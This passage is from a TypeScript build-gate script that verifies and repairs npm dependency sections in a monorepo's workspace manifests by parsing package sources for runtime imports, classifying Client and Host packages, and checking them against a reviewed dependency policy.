/**
 * Verify and repair npm dependency sections from published Client and Host faces, and keep root-provided type
 * packages out of workspace manifests.
 */

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { spawnSync } from 'node:child_process'
import { existsSync, globSync, readFileSync, writeFileSync } from 'node:fs'
import { availableParallelism } from 'node:os'
import { dirname, extname, join, normalize, relative, resolve, sep } from 'node:path'
import { pathToFileURL } from 'node:url'
import { Worker } from 'node:worker_threads'
import ts from 'typescript'
import { WorkspaceTypertGenerator } from '../packages/typert/generator/src/workspace.ts'
import { PACKAGE_ASSET_EXPORT } from '../packages/client/modules/src/assets.ts'
import { writeModuleGraph } from './gen-module-graph.ts'
import {
  hasClientDeclaration,
  PACKAGE_DEPENDENCY_POLICY,
  type PackageDependencyPolicy,
} from './package-dependency-policy.ts'
import type {
  SourceUsesWorkerRequest,
  SourceUsesWorkerResult,
} from './package-source-uses.worker.ts'
import {
  ROOT_TYPE_PACKAGES,
  addUse,
  normalizePath,
  collectRuntimeLocalSourceSpecifiers,
  declaredSections,
  mutableSection,
  packageNameOf,
  readAllSourceUses,
  section,
  type DependencySection,
} from './source-parse-uses.ts'

const GATE = 'verify-package-dependencies'
const CORDIS = '@deepseek-ai/cordis'
/**
 * Type packages declared only in the root devDependencies. Each package-local pnpm link is one more
 * location that TypeScript scans when it computes module specifiers for every JSX file.
 */
function workspaceRange(name: string): 'workspace:*' | 'workspace:~' {
  return name === '@deepseek-ai/dsh' || name.startsWith('@deepseek-ai/dsh-') ? 'workspace:*' : 'workspace:~'
}
const RELEASE_MANIFEST_GLOB = 'packages/!(experimental)/*/package.json'
/** Every package group, experimental included, follows the same published dependency policy. */
const POLICY_MANIFEST_GLOB = 'packages/*/*/package.json'
const WORKSPACE_MANIFEST_GLOBS = [
  'apps/*/package.json',
  'packages/*/*/package.json',
  'vendor/*/package.json',
]


export type PackageDependencyRole = 'client-only' | 'client-host' | 'configured-host'

/** One workspace package the dependency policy covers, with its resolved role. */
export type SelectedWorkspacePackage = WorkspacePackageManifest & { readonly role: PackageDependencyRole }

/** Upper bound on source-walk workers: each one pays its own TypeScript module load. */
export const MAX_DEPENDENCY_WORKERS = 16

/** Manifest fields read and repaired by the package dependency policy. */
export interface PackageDependencyManifest {
  name?: string
  version?: string
  exports?: unknown
  dependencies?: Record<string, string>
  devDependencies?: Record<string, string>
  optionalDependencies?: Record<string, string>
  peerDependencies?: Record<string, string>
  peerDependenciesMeta?: Record<string, unknown>
  dsh?: { client?: { inject?: string[] } }
}

/** One workspace package and its source location. */
export interface WorkspacePackageManifest {
  readonly dir: string
  readonly manifestPath: string
  readonly manifest: PackageDependencyManifest
  readonly name: string
}

/** Source and manifest facts for one package covered by the policy. */
export interface PackageDependencyFacts {
  readonly manifestPath: string
  readonly role: PackageDependencyRole
  readonly manifest: PackageDependencyManifest
  readonly workspaceNames: ReadonlySet<string>
  readonly allSourceUses: ReadonlyMap<string, readonly string[]>
  readonly hostRuntimeSourceUses: ReadonlyMap<string, readonly string[]>
  readonly hostRuntimeExportUses: readonly HostRuntimeExportUse[]
  readonly peerRequiredHostDependencies: ReadonlySet<string>
  readonly configurationOnlyDevDependencies: ReadonlySet<string>
  readonly clientInject: ReadonlySet<string>
}

/** One runtime export used by an authored or generated Host module. */
export interface HostRuntimeExportUse {
  readonly packageName: string
  readonly specifier: string
  readonly exportName: string
  readonly sourcePath: string
  readonly line: number
  readonly column: number
  readonly sourceLine: string
}

/** Complete policy input read from the repository. */
export interface PackageDependencyState {
  readonly facts: readonly PackageDependencyFacts[]
  readonly packages: readonly WorkspacePackageManifest[]
  readonly policyViolations: readonly string[]
  readonly workspaceNames: ReadonlySet<string>
}

export interface ExpectedPackageDependency {
  readonly section: 'dependencies' | 'devDependencies' | 'peer-dev'
  readonly origins: readonly string[]
}

export function readWorkspacePackageManifests(root: string): {
  all: WorkspacePackageManifest[]
  release: WorkspacePackageManifest[]
  policy: WorkspacePackageManifest[]
} {
  const read = (manifestPath: string): WorkspacePackageManifest => {
    const manifest = JSON.parse(readFileSync(resolve(root, manifestPath), 'utf8')) as PackageDependencyManifest
    if (typeof manifest.name !== 'string') throw new Error(`${manifestPath}: missing package name`)
    return {
      dir: dirname(manifestPath),
      manifestPath,
      manifest,
      name: manifest.name,
    }
  }
  const all = globSync(WORKSPACE_MANIFEST_GLOBS, { cwd: root }).map(normalizePath).sort().map(read)
  const subset = (pattern: string): WorkspacePackageManifest[] => {
    const paths = new Set(globSync(pattern, { cwd: root }).map(normalizePath))
    return all.filter(pkg => paths.has(pkg.manifestPath))
  }
  return { all, release: subset(RELEASE_MANIFEST_GLOB), policy: subset(POLICY_MANIFEST_GLOB) }
}

function duplicates(values: readonly string[]): string[] {
  const seen = new Set<string>()
  const duplicated = new Set<string>()
  for (const value of values) {
    if (seen.has(value)) duplicated.add(value)
    seen.add(value)
  }
  return [...duplicated].sort()
}

/** Discover Client faces and configured Host packages, validating explicit overrides. */
export function discoverPackageDependencyScope(
  packages: readonly WorkspacePackageManifest[],
  policy: PackageDependencyPolicy,
): { selected: Array<WorkspacePackageManifest & { role: PackageDependencyRole }>; violations: string[] } {
  const violations: string[] = []
  const byName = new Map(packages.map(pkg => [pkg.name, pkg]))
  const include = new Set(policy.clientFaceInclude)
  const exclude = new Set(policy.clientFaceExclude)
  const host = new Set(policy.hostPackages)

  for (const [field, values] of [
    ['clientFaceInclude', policy.clientFaceInclude],
    ['clientFaceExclude', policy.clientFaceExclude],
    ['hostPackages', policy.hostPackages],
  ] as const) {
    for (const name of duplicates(values)) violations.push(`${field} lists ${name} more than once`)
    for (const name of values) {
      if (!byName.has(name)) violations.push(`${field} names unknown package ${name}`)
    }
  }
  for (const name of include) {
    if (exclude.has(name)) violations.push(`${name} appears in both clientFaceInclude and clientFaceExclude`)
    const pkg = byName.get(name)
    if (pkg !== undefined
      && (pkg.manifestPath.startsWith('packages/client/') || hasClientDeclaration(pkg.manifest.dsh))) {
      violations.push(`clientFaceInclude redundantly names automatically discovered package ${name}`)
    }
  }
  for (const name of exclude) {
    const pkg = byName.get(name)
    if (pkg !== undefined && pkg.manifestPath.startsWith('packages/client/')) {
      violations.push(`clientFaceExclude cannot exempt packages/client package ${name}`)
    } else if (pkg !== undefined && !hasClientDeclaration(pkg.manifest.dsh)) {
      violations.push(`clientFaceExclude names ${name}, which declares no dsh.client entry`)
    }
  }

  const selected: Array<WorkspacePackageManifest & { role: PackageDependencyRole }> = []
  for (const pkg of packages) {
    const clientDirectory = pkg.manifestPath.startsWith('packages/client/')
    const clientHost = (hasClientDeclaration(pkg.manifest.dsh) || include.has(pkg.name)) && !exclude.has(pkg.name)
    const clientOnly = clientDirectory && !clientHost
    const configuredHost = host.has(pkg.name)
    if (configuredHost && (clientHost || clientOnly)) {
      violations.push(`hostPackages redundantly names Client-faced package ${pkg.name}`)
    }
    const role = clientHost ? 'client-host' : clientOnly ? 'client-only' : configuredHost ? 'configured-host' : undefined
    if (role !== undefined) selected.push({ ...pkg, role })
  }
  return {
    selected: selected.sort((left, right) => left.manifestPath.localeCompare(right.manifestPath)),
    violations: [...new Set(violations)].sort(),
  }
}

const NAMESPACE_RUNTIME_EXPORT = '*'
const SIDE_EFFECT_RUNTIME_EXPORT = '(side effect)'

interface RuntimeSourceExportUse {
  readonly specifier: string
  readonly exportName: string
  readonly line: number
  readonly column: number
  readonly sourceLine: string
}

/** Collect exact runtime exports imported or re-exported by one source file. */
export function collectRuntimeSourceExportUses(path: string, source: string): RuntimeSourceExportUse[] {
  const sourceFile = ts.createSourceFile(path, source, ts.ScriptTarget.Latest, true)
  const uses = new Map<string, RuntimeSourceExportUse>()
  const sourceLines = source.split(/\r?\n/u)
  const lazyRequireBindings = new Set<string>()
  const lazyRequireNamespaces = new Set<string>()
  for (const statement of sourceFile.statements) {
    if (!ts.isImportDeclaration(statement)
      || !ts.isStringLiteralLike(statement.moduleSpecifier)
      || statement.moduleSpecifier.text !== '@deepseek-ai/dsh-lazy-require') continue
    const bindings = statement.importClause?.namedBindings
    if (bindings !== undefined && ts.isNamespaceImport(bindings)) {
      lazyRequireNamespaces.add(bindings.name.text)
    } else if (bindings !== undefined) {
      for (const element of bindings.elements) {
        if ((element.propertyName ?? element.name).text === 'createLazyRequire') {
          lazyRequireBindings.add(element.name.text)
        }
      }
    }
  }
  const record = (specifier: string, exportName: string, locationNode: ts.Node): void => {
    const key = `${specifier}\0${exportName}`
    if (uses.has(key)) return
    const position = sourceFile.getLineAndCharacterOfPosition(locationNode.getStart(sourceFile))
    uses.set(key, {
      specifier,
      exportName,
      line: position.line + 1,
      column: position.character + 1,
      sourceLine: sourceLines[position.line]?.trim() ?? '',
    })
  }
  const add = (
    specifierNode: ts.Expression | undefined,
    exportName: string,
    locationNode: ts.Node = specifierNode ?? sourceFile,
  ): void => {
    if (specifierNode === undefined || !ts.isStringLiteralLike(specifierNode)) return
    if (packageNameOf(specifierNode.text) === undefined) return
    record(specifierNode.text, exportName, locationNode)
  }
  const visit = (node: ts.Node): void => {
    if (ts.isImportDeclaration(node)) {
      const clause = node.importClause
      if (clause === undefined) {
        add(node.moduleSpecifier, SIDE_EFFECT_RUNTIME_EXPORT)
      } else if (clause.phaseModifier !== ts.SyntaxKind.TypeKeyword) {
        if (clause.name !== undefined) add(node.moduleSpecifier, 'default', clause.name)
        const bindings = clause.namedBindings
        if (bindings !== undefined && ts.isNamespaceImport(bindings)) {
          add(node.moduleSpecifier, NAMESPACE_RUNTIME_EXPORT, bindings.name)
        } else if (bindings !== undefined && bindings.elements.length === 0) {
          add(node.moduleSpecifier, SIDE_EFFECT_RUNTIME_EXPORT)
        } else if (bindings !== undefined) {
          for (const element of bindings.elements) {
            const imported = element.propertyName ?? element.name
            if (!element.isTypeOnly) add(node.moduleSpecifier, imported.text, imported)
          }
        }
      }
    } else if (ts.isExportDeclaration(node) && !node.isTypeOnly) {
      const clause = node.exportClause
      if (clause === undefined || ts.isNamespaceExport(clause)) {
        add(node.moduleSpecifier, NAMESPACE_RUNTIME_EXPORT)
      } else if (clause.elements.length === 0) {
        add(node.moduleSpecifier, SIDE_EFFECT_RUNTIME_EXPORT)
      } else {
        for (const element of clause.elements) {
          const imported = element.propertyName ?? element.name
          if (!element.isTypeOnly) add(node.moduleSpecifier, imported.text, imported)
        }
      }
    } else if (ts.isImportEqualsDeclaration(node)
      && !node.isTypeOnly
      && ts.isExternalModuleReference(node.moduleReference)) {
      add(node.moduleReference.expression, NAMESPACE_RUNTIME_EXPORT, node.name)
    } else if (ts.isCallExpression(node)) {
      const lazyRequire = ts.isIdentifier(node.expression)
        ? lazyRequireBindings.has(node.expression.text)
        : ts.isPropertyAccessExpression(node.expression)
          && ts.isIdentifier(node.expression.expression)
          && lazyRequireNamespaces.has(node.expression.expression.text)
          && node.expression.name.text === 'createLazyRequire'
      if (node.expression.kind === ts.SyntaxKind.ImportKeyword
        || ts.isIdentifier(node.expression) && node.expression.text === 'require'
        || lazyRequire) add(node.arguments[0], NAMESPACE_RUNTIME_EXPORT)
    } else if (ts.isJsxElement(node) || ts.isJsxSelfClosingElement(node) || ts.isJsxFragment(node)) {
      record('react/jsx-runtime', NAMESPACE_RUNTIME_EXPORT, node)
    }
    ts.forEachChild(node, visit)
  }
  visit(sourceFile)
  return [...uses.values()].sort((left, right) =>
    left.specifier.localeCompare(right.specifier)
    || left.exportName.localeCompare(right.exportName)
    || left.line - right.line
    || left.column - right.column)
}

function resolveLocal(importer: string, specifier: string): string | undefined {
  const raw = resolve(dirname(importer), specifier)
  const candidates = extname(raw) === ''
    ? [`${raw}.ts`, `${raw}.tsx`, `${raw}.mts`, `${raw}.cts`, join(raw, 'index.ts'), join(raw, 'index.tsx')]
    : [raw, raw.replace(/\.js$/, '.ts'), raw.replace(/\.jsx?$/, '.tsx'), raw.replace(/\.mjs$/, '.mts'), raw.replace(/\.cjs$/, '.cts')]
  return candidates.find(candidate => existsSync(candidate))
}

function nodeExportTargets(value: unknown): string[] {
  if (typeof value === 'string') return /\.[cm]?js$/.test(value) ? [value] : []
  if (Array.isArray(value)) return value.flatMap(nodeExportTargets)
  if (value === null || typeof value !== 'object') return []
  return Object.entries(value)
    .filter(([condition]) => ['node', 'import', 'require', 'default'].includes(condition))
    .flatMap(([, target]) => nodeExportTargets(target))
}

function hasGeneratedHostExport(pkg: WorkspacePackageManifest): boolean {
  const exports = pkg.manifest.exports
  return exports !== null && typeof exports === 'object'
    && nodeExportTargets((exports as Record<string, unknown>)['./typert']).includes('./lib/typert.host.js')
}

/** Generate Host modules in memory, without the build plugin's artifact writes. */
function generatedHostSources(root: string, packages: readonly WorkspacePackageManifest[]): ReadonlyMap<string, string> {
  const selected = packages.filter(hasGeneratedHostExport)
  if (selected.length === 0) return new Map()
  const artifacts = new WorkspaceTypertGenerator(root).generate(selected.map(pkg => pkg.name), ['host'])
  const sources = new Map(artifacts.map(artifact => [artifact.package, artifact.js]))
  for (const pkg of selected) {
    if (!sources.has(pkg.name)) throw new Error(`${pkg.manifestPath}: declared Host Typert export has no generated module`)
  }
  return sources
}

/**
 * Source-backed Node exports. Generated Typert artifacts have no standalone source entry; `./client`, `./src`, and
 * package-asset subpaths publish no Host code.
 */
function hostSourceEntries(root: string, pkg: WorkspacePackageManifest): string[] {
  const entry = resolve(root, pkg.dir, 'src/index.ts')
  if (!existsSync(entry)) {
    throw new Error(`${pkg.manifestPath}: Host runtime entry ${normalizePath(relative(root, entry))} does not exist`)
  }
  const entries = new Set([entry])
  const exports = pkg.manifest.exports
  if (exports === null || typeof exports !== 'object') return [...entries]
  for (const [subpath, declaration] of Object.entries(exports as Record<string, unknown>)) {
    if (subpath === '.' || subpath === './package.json' || subpath === PACKAGE_ASSET_EXPORT
      || /^\.\/(?:client|src)(?:\/|$)/.test(subpath)) continue
    const types = declaration !== null && typeof declaration === 'object' && 'types' in declaration
      ? declaration.types
      : undefined
    for (const runtime of nodeExportTargets(declaration)) {
      const generatedFace = subpath === './typert' ? 'host' : subpath === './remote' ? 'remote-client' : undefined
      if (generatedFace !== undefined
        && runtime === `./lib/typert.${generatedFace}.js`
        && types === `./lib/typert.${generatedFace}.d.ts`) continue
      const target = typeof types === 'string' && types.startsWith('./lib/types/') ? types : runtime
      if (!target.startsWith('./lib/')) {
        throw new Error(`${pkg.manifestPath}: Host export ${subpath} cannot map ${target} to a source entry`)
      }
      const source = target.replace(/^\.\/lib\/(?:types\/)?/, './src/').replace(/\.d\.([cm]?)ts$/, '.$1js')
      const matched = source.includes('*')
        ? globSync(source.replace(/\.[cm]?js$/, '.{ts,tsx,mts,cts}'), { cwd: resolve(root, pkg.dir) })
          .map(path => resolve(root, pkg.dir, path))
        : [resolveLocal(resolve(root, pkg.manifestPath), source)].filter(path => path !== undefined)
      if (matched.length === 0) {
        throw new Error(`${pkg.manifestPath}: Host export ${subpath} has no source entry for ${target}`)
      }
      for (const path of matched) entries.add(path)
    }
  }
  return [...entries].sort()
}

/** tsdown build faces the repository build runs; each package config contributes its configs under both. */
const BUILD_FACES = ['host', 'client'] as const

/** One tsdown configuration as far as Host entry discovery reads it. */
interface BuildEntryConfig {
  readonly entry?: unknown
  readonly platform?: unknown
}

/** Flatten a tsdown entry declaration to its paths: a string, a list, or an output-name map. */
function buildEntryPaths(entry: unknown, configPath: string): string[] {
  if (entry === undefined || entry === '') return []
  if (typeof entry === 'string') return [entry]
  if (Array.isArray(entry) && entry.every(value => typeof value === 'string')) return entry
  if (entry !== null && typeof entry === 'object' && !Array.isArray(entry)
    && Object.values(entry).every(value => typeof value === 'string')) return Object.values(entry) as string[]
  throw new Error(`${configPath}: tsdown entry ${JSON.stringify(entry)} is not a path, a path list, or an output-name map`)
}

/**
 * Read the Host-side source entries a package-local `tsdown.config.ts` builds, such as Worker-thread and child-process
 * entries that no package export names. The config is evaluated under every repository build face; configs for the
 * browser platform and entries under `src/client/` (Client faces, including the Node Client half) are not Host
 * entries. A package without a local config builds only the workspace default `index` and `startup` entries, which
 * its `src/index.ts` and exports already cover.
 * @param root - Repository containing the package.
 * @param pkg - Package whose build configuration is read.
 * @returns Absolute source paths, sorted; empty without a package-local config.
 * @throws {Error} when the config has no usable default export or an entry has no source module.
 */
export async function readHostBuildEntries(root: string, pkg: WorkspacePackageManifest): Promise<string[]> {
  const configPath = resolve(root, pkg.dir, 'tsdown.config.ts')
  if (!existsSync(configPath)) return []
  const display = normalizePath(relative(root, configPath))
  const loaded = await import(pathToFileURL(configPath).href) as { default?: unknown }
  const exported = loaded.default
  if (exported === undefined || exported === null) throw new Error(`${display}: tsdown config has no default export`)
  const configs: BuildEntryConfig[] = []
  for (const face of BUILD_FACES) {
    const value: unknown = typeof exported === 'function'
      ? await (exported as (inline: { env: Record<string, string> }) => unknown)({ env: { DSH_BUILD_FACE: face } })
      : exported
    configs.push(...(Array.isArray(value) ? value : [value]) as BuildEntryConfig[])
  }
  const packageDir = resolve(root, pkg.dir)
  const clientDir = join(packageDir, 'src', 'client') + sep
  const entries = new Set<string>()
  for (const config of configs) {
    if (config.platform === 'browser') continue
    for (const path of buildEntryPaths(config.entry, display)) {
      if (!/^(?:\.\/)?(?:lib\/types|src)\//.test(path)) {
        throw new Error(`${display}: tsdown entry ${path} cannot map to a source entry`)
      }
      const source = path.replace(/^(?:\.\/)?(?:lib\/types|src)\//, './src/')
      const matched = /[*{]/.test(source)
        ? globSync(source.replace(/\.[cm]?[jt]sx?$/, '.{ts,tsx,mts,cts}'), { cwd: packageDir }).map(match => resolve(packageDir, match))
        : [resolveLocal(resolve(root, pkg.manifestPath), source)].filter(match => match !== undefined)
      if (matched.length === 0 && !/[*{]/.test(source)) {
        throw new Error(`${display}: tsdown entry ${path} has no source module`)
      }
      for (const match of matched) if (!match.startsWith(clientDir)) entries.add(match)
    }
  }
  return [...entries].sort()
}

function readHostRuntimeUses(
  root: string,
  pkg: WorkspacePackageManifest,
  hostBuildEntries: readonly string[],
  generatedHostSource?: string,
): {
  packageUses: Map<string, string[]>
  exportUses: HostRuntimeExportUse[]
} {
  const packageUses = new Map<string, string[]>()
  const exportUses = new Map<string, HostRuntimeExportUse>()
  const seen = new Set<string>()
  const collect = (displayPath: string, source: string): void => {
    for (const use of collectRuntimeSourceExportUses(displayPath, source)) {
      const name = packageNameOf(use.specifier)
      if (name === undefined) continue
      addUse(packageUses, name, displayPath)
      const fact = { packageName: name, ...use, sourcePath: displayPath }
      exportUses.set(`${use.specifier}\0${use.exportName}\0${displayPath}\0${String(use.line)}\0${String(use.column)}`, fact)
    }
  }
  const visit = (path: string): void => {
    const normalized = normalize(path)
    if (seen.has(normalized)) return
    seen.add(normalized)
    const source = readFileSync(normalized, 'utf8')
    const displayPath = normalizePath(relative(root, normalized))
    collect(displayPath, source)
    for (const specifier of collectRuntimeLocalSourceSpecifiers(normalized, source)) {
      const target = resolveLocal(normalized, specifier)
      if (target !== undefined) visit(target)
    }
  }
  for (const entry of [...hostSourceEntries(root, pkg), ...hostBuildEntries]) visit(entry)
  const generated = generatedHostSource ?? generatedHostSources(root, [pkg]).get(pkg.name)
  if (generated !== undefined) collect(`${normalizePath(pkg.dir)}/lib/typert.host.js`, generated)
  return {
    packageUses,
    exportUses: [...exportUses.values()].sort((left, right) =>
      left.packageName.localeCompare(right.packageName)
      || left.specifier.localeCompare(right.specifier)
      || left.exportName.localeCompare(right.exportName)
      || left.sourcePath.localeCompare(right.sourcePath)
      || left.line - right.line
      || left.column - right.column),
  }
}

/**
 * Read authored and generated source usage for one already-classified package.
 * @param root - Repository containing source files and face tsconfigs.
 * @param pkg - Package manifest and directory.
 * @param role - Selected dependency policy role.
 * @param workspaceNames - Workspace package identities.
 * @param policy - Reviewed Host exports, required services, and development-only relationships.
 * @param generatedHostSource - Host module already emitted in memory by a batched Typert pass.
 * @returns Source-derived dependency facts without writing build artifacts; Host roles include the build entries
 * {@link readHostBuildEntries} reads from the package's tsdown config.
 */
export async function readPackageDependencyFacts(
  root: string,
  pkg: WorkspacePackageManifest,
  role: PackageDependencyRole,
  workspaceNames: ReadonlySet<string>,
  policy: PackageDependencyPolicy = PACKAGE_DEPENDENCY_POLICY,
  generatedHostSource?: string,
  precomputedSourceUses?: Map<string, string[]>,
): Promise<PackageDependencyFacts> {
  const inject = pkg.manifest.dsh?.client?.inject ?? []
  const hostRuntime = role === 'client-only'
    ? { packageUses: new Map<string, string[]>(), exportUses: [] }
    : readHostRuntimeUses(root, pkg, await readHostBuildEntries(root, pkg), generatedHostSource)
  const servicePeers = policy.requiredServicePeers?.[pkg.name] ?? []
  const allSourceUses = precomputedSourceUses ?? readAllSourceUses(root, pkg)
  for (const name of servicePeers) {
    if (!workspaceNames.has(name) || !allSourceUses.has(name)) {
      throw new Error(`${pkg.manifestPath}: requiredServicePeers must name a referenced workspace package: ${name}`)
    }
  }
  return {
    manifestPath: pkg.manifestPath,
    role,
    manifest: pkg.manifest,
    workspaceNames,
    allSourceUses,
    hostRuntimeSourceUses: hostRuntime.packageUses,
    hostRuntimeExportUses: hostRuntime.exportUses,
    peerRequiredHostDependencies: new Set([
      ...hostRuntime.exportUses
        .filter(use => policy.peerRequiredHostExports[use.specifier]?.includes(use.exportName) === true)
        .map(use => use.packageName),
      ...servicePeers,
    ]),
    configurationOnlyDevDependencies: new Set(
      policy.configurationOnlyDevDependencies[pkg.manifest.name ?? ''] ?? [],
    ),
    clientInject: new Set(inject.map(packageNameOf).filter(name => name !== undefined)),
  }
}

/** Validate reviewed Host export classifications against current source facts. */
export function collectHostDependencyExportPolicyViolations(
  facts: readonly PackageDependencyFacts[],
  workspaceNames: ReadonlySet<string>,
  policy: Pick<PackageDependencyPolicy, 'duplicateSafePackages' | 'peerRequiredHostExports' | 'safeHostDependencyExports'>,
): string[] {
  const violations: string[] = []
  const allRuntimeUses = facts.flatMap(fact => fact.hostRuntimeExportUses)
  const duplicateSafePackages = new Set(policy.duplicateSafePackages ?? [])
  for (const packageName of duplicates(policy.duplicateSafePackages ?? [])) {
    violations.push(`duplicateSafePackages lists ${packageName} more than once`)
  }
  for (const packageName of duplicateSafePackages) {
    if (!workspaceNames.has(packageName)) {
      violations.push(`duplicateSafePackages names unknown workspace package ${packageName}`)
    }
  }
  const classifications = [
    ['safeHostDependencyExports', policy.safeHostDependencyExports],
    ['peerRequiredHostExports', policy.peerRequiredHostExports],
  ] as const
  for (const [field, entries] of classifications) {
    for (const [specifier, exportNames] of Object.entries(entries)) {
      const provider = packageNameOf(specifier)
      if (provider === undefined || !workspaceNames.has(provider)) {
        violations.push(`${field} specifier ${specifier} is not a workspace package`)
      } else if (duplicateSafePackages.has(provider)) {
        violations.push(`${field} redundantly classifies duplicate-install-safe package ${specifier}`)
      }
      if (exportNames.length === 0) {
        violations.push(`${field} lists no exports for ${specifier}`)
      }
      for (const exportName of duplicates(exportNames)) {
        violations.push(`${field} lists ${specifier} export ${exportName} more than once`)
      }
      for (const exportName of exportNames) {
        if (exportName === '' || exportName === NAMESPACE_RUNTIME_EXPORT || exportName === SIDE_EFFECT_RUNTIME_EXPORT) {
          violations.push(`${field} cannot classify unbounded ${specifier} export ${exportName}`)
          continue
        }
        if (!allRuntimeUses.some(use => use.specifier === specifier && use.exportName === exportName)) {
          violations.push(`${field} lists unused ${specifier} export ${exportName}`)
        }
        if (field === 'safeHostDependencyExports'
          && policy.peerRequiredHostExports[specifier]?.includes(exportName) === true) {
          violations.push(`${specifier} export ${exportName} appears in both Host export classifications`)
        }
      }
    }
  }

  for (const fact of facts) {
    for (const use of fact.hostRuntimeExportUses) {
      if (use.packageName === fact.manifest.name || use.packageName === CORDIS) continue
      if (!workspaceNames.has(use.packageName)) continue
      if (duplicateSafePackages.has(use.packageName)) continue
      if (policy.safeHostDependencyExports[use.specifier]?.includes(use.exportName) === true) continue
      if (policy.peerRequiredHostExports[use.specifier]?.includes(use.exportName) === true) continue
      violations.push(
        `${use.sourcePath}:${String(use.line)}:${String(use.column)}: `
        + `${use.specifier}#${use.exportName} is not classified as safe or peer-required — ${use.sourceLine}`,
      )
    }
  }
  return violations.sort()
}

/**
 * Read every package covered by the current dependency policy.
 * @param root - Repository containing the workspace manifests, sources, and package build configs.
 * @param policy - Reviewed scope overrides and Host export classifications.
 * @returns Facts for every covered package, the covered manifests, and policy configuration violations.
 */
export async function readPackageDependencyState(
  root: string,
  policy: PackageDependencyPolicy = PACKAGE_DEPENDENCY_POLICY,
): Promise<PackageDependencyState> {
  const packages = readWorkspacePackageManifests(root)
  const workspaceNames = new Set(packages.all.map(pkg => pkg.name))
  const discovered = discoverPackageDependencyScope(packages.policy, policy)
  const generated = generatedHostSources(root, discovered.selected.filter(pkg => pkg.role !== 'client-only'))
  const facts = await readPackageDependencyFactsConcurrently(root, discovered.selected, workspaceNames, policy, generated)
  const selectedNames = new Set(facts.map(fact => fact.manifest.name))
  return {
    facts,
    packages: packages.policy,
    policyViolations: [
      ...discovered.violations,
      ...collectHostDependencyExportPolicyViolations(facts, workspaceNames, policy),
      ...(['configurationOnlyDevDependencies', 'requiredServicePeers'] as const).flatMap(field =>
        Object.keys(policy[field] ?? {})
          .filter(name => !selectedNames.has(name))
          .map(name => `${field} names unmanaged package ${name}`)),
    ].sort(),
    workspaceNames,
  }
}

/**
 * Read dependency facts for every selected package, walking package sources in parallel.
 *
 * Walking a package's `src` tree with the TypeScript parser is the expensive part of
 * this gate and shares no state across packages, so those walks run in worker threads
 * while the caller's package order is preserved for the policy checks.
 * @param root - Repository containing the workspace sources and build configs.
 * @param packages - Selected packages, in policy order.
 * @param workspaceNames - Identities of every workspace package.
 * @param policy - Reviewed scope overrides and Host export classifications.
 * @param generated - Host modules the batched Typert pass emitted in memory, keyed by package name.
 * @param workers - Worker count for the source walk; defaults to the host CPU count, capped at {@link MAX_DEPENDENCY_WORKERS}.
 * @returns Facts in the same order as `packages`.
 */
export async function readPackageDependencyFactsConcurrently(
  root: string,
  packages: readonly SelectedWorkspacePackage[],
  workspaceNames: ReadonlySet<string>,
  policy: PackageDependencyPolicy,
  generated: ReadonlyMap<string, string>,
  workers = Math.min(availableParallelism(), packages.length, MAX_DEPENDENCY_WORKERS),
): Promise<PackageDependencyFacts[]> {
  const sourceUses = await readSourceUses(root, packages, workers)
  const facts: PackageDependencyFacts[] = []
  for (const pkg of packages) {
    facts.push(await readPackageDependencyFacts(
      root,
      pkg,
      pkg.role,
      workspaceNames,
      policy,
      generated.get(pkg.name),
      sourceUses.get(pkg.dir),
    ))
  }
  return facts
}

/** Source uses per package directory, collected either in-process or by worker threads. */
async function readSourceUses(
  root: string,
  packages: readonly SelectedWorkspacePackage[],
  workers: number,
): Promise<Map<string, Map<string, string[]>>> {
  if (workers < 2 || packages.length < 2) {
    return new Map(packages.map(pkg => [pkg.dir, readAllSourceUses(root, pkg)]))
  }
  const sizes = sliceSizes(packages.length, workers)
  const tasks = packages.map((pkg, index) => ({ index, dir: pkg.dir, name: pkg.name, manifest: pkg.manifest }))
  const slices: typeof tasks[] = []
  let offset = 0
  for (const size of sizes) {
    slices.push(tasks.slice(offset, offset + size))
    offset += size
  }
  const collected = (await Promise.all(slices.map(async slice => runSourceUsesWorker(root, slice)))).flat()
  const byName = new Map(collected.map(result => [result.name, result.uses]))
  return new Map(packages.map(pkg => [pkg.dir, byName.get(pkg.name) ?? new Map<string, string[]>()]))
}

/**
 * Run one slice of packages in a worker thread.
 * @param root - Repository containing the workspace sources.
 * @param tasks - Packages this worker walks.
 * @returns one result per task.
 * @throws If the worker crashes or exits before reporting.
 */
function runSourceUsesWorker(root: string, tasks: readonly SourceUsesTaskForWorker[]): Promise<SourceUsesWorkerResult[]> {
  const request: SourceUsesWorkerRequest = { root, tasks }
  const url = new URL('./package-source-uses.worker.ts', import.meta.url)
  return new Promise((resolveResults, rejectResults) => {
    const worker = new Worker(url, { workerData: request })
    let settled = false
    worker.once('message', (results: SourceUsesWorkerResult[]) => {
      settled = true
      void worker.terminate()
      resolveResults(results)
    })
    worker.once('error', (error) => {
      if (settled) return
      settled = true
      rejectResults(error)
    })
    worker.once('exit', (code) => {
      if (settled) return
      settled = true
      rejectResults(new Error(`${GATE}: source-uses worker exited with ${String(code)} before reporting`))
    })
  })
}

interface SourceUsesTaskForWorker {
  readonly index: number
  readonly dir: string
  readonly name: string
  readonly manifest: PackageDependencyManifest
}

/**
 * Distribute a task count over a worker count as evenly as possible.
 * @param tasks - Number of tasks to place.
 * @param workers - Number of workers that must stay busy.
 * @returns One slice size per non-empty slice.
 */
export function sliceSizes(tasks: number, workers: number): number[] {
  const slices = Math.min(tasks, Math.max(1, workers))
  const base = Math.floor(tasks / slices)
  const remainder = tasks % slices
  return Array.from({ length: slices }, (_, index) => base + (index < remainder ? 1 : 0))
}

/** Derive the required npm section for each relationship owned by the policy. */
export function expectedPackageDependencies(
  facts: PackageDependencyFacts,
): ReadonlyMap<string, ExpectedPackageDependency> {
  const expected = new Map<string, { section: ExpectedPackageDependency['section']; origins: Set<string> }>()
  const add = (name: string, sectionName: ExpectedPackageDependency['section'], origin: string): void => {
    if (name === facts.manifest.name || name === CORDIS) return
    const current = expected.get(name)
    const section = current?.section === 'peer-dev' || sectionName === 'peer-dev'
      ? 'peer-dev'
      : current?.section === 'dependencies' || sectionName === 'dependencies'
        ? 'dependencies'
        : 'devDependencies'
    expected.set(name, { section, origins: new Set([...(current?.origins ?? []), origin]) })
  }

  expected.set(CORDIS, { section: 'peer-dev', origins: new Set(['shared Cordis runtime']) })
  for (const [name, paths] of facts.allSourceUses) {
    for (const path of paths) add(name, 'devDependencies', path)
  }
  if (facts.role !== 'configured-host') {
    for (const sectionName of ['dependencies', 'optionalDependencies'] as const) {
      for (const name of Object.keys(facts.manifest[sectionName] ?? {})) {
